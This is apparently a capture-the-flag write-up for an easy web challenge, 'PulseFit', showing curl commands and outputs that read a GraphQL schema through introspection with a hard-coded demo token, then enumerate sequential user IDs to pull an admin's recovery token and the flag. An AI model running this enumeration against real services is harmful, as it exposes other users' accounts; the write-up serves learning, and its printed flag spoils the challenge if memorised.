---
title: "PulseFit"
ctf: "T3rmin$tord CTF 2026"
date: 2026-12-05
category: web
difficulty: easy
points: 150
flag_format: "t3rm26{...}"
author: "novacreme"
---

# PulseFit

PulseFit's dashboard is a thin GraphQL client, and introspection is left enabled. The schema exposes a `user(id: ID!)` query and a `recoveryToken` field without any per-user authorization. That let the demo bearer token read coach Amina's account by guessing her sequential ID.

## Finding the demo token

The dashboard HTML contains the GraphQL client and a hard-coded demo bearer token:

```javascript
const TOKEN = "pf_demo_6f3a9c21b74e";
fetch("/graphql", { ... Authorization: "Bearer " + TOKEN })
```

The normal query returns the demo member:

```graphql
{ me { username } workouts { title minutes } }
```

```json
{"data":{"me":{"username":"sam_k"},"workouts":[...]}}
```

## Introspection was left on

Introspection is enabled, so the full schema is readable:

```bash
curl -s http://51.21.161.249:3005/graphql \
  -H 'Content-Type: application/json' \
  -H 'Authorization: Bearer pf_demo_6f3a9c21b74e' \
  -d '{"query":"{ __schema { types { name fields { name } } } }"}'
```

Relevant parts:

```graphql
type Query {
  me: User
  user(id: ID!): User
  workouts: [Workout!]!
}

type User {
  id: ID!
  username: String!
  email: String!
  role: String!
  recoveryToken: String
}
```

Every `User` exposes `recoveryToken`, and `user(id:)` takes an arbitrary ID.

## Reading coach Amina's account

Get our own ID first, then enumerate the small sequential ID space:

```bash
curl -s http://51.21.161.249:3005/graphql \
  -H 'Content-Type: application/json' \
  -H 'Authorization: Bearer pf_demo_6f3a9c21b74e' \
  -d '{"query":"{ me { id username role recoveryToken } }"}'
```

```json
{"data":{"me":{"id":"7","username":"sam_k","role":"member",
  "recoveryToken":"RT-member-7-7a1c9e"}}}
```

ID `1` belongs to the coach:

```bash
curl -s http://51.21.161.249:3005/graphql \
  -H 'Content-Type: application/json' \
  -H 'Authorization: Bearer pf_demo_6f3a9c21b74e' \
  -d '{"query":"query($id:ID!){ user(id:$id){ id username email role recoveryToken } }",
       "variables":{"id":"1"}}'
```

```json
{"data":{"user":{"id":"1","username":"coach_amina",
  "email":"amina@pulsefit.example","role":"admin",
  "recoveryToken":"{gr4phql_1ntr0sp3ct10n_3xp0s3s_t00_much}"}}}
```

The exposed token is the braced flag body, so the submission flag is
`t3rm26` + that value.

## What I took from it

- Introspection gave me the schema instead of guessing field names.
- The IDs were sequential, so one query for me was enough to find the admin at id 1.

## Flag

```text
t3rm26{gr4phql_1ntr0sp3ct10n_3xp0s3s_t00_much}
```
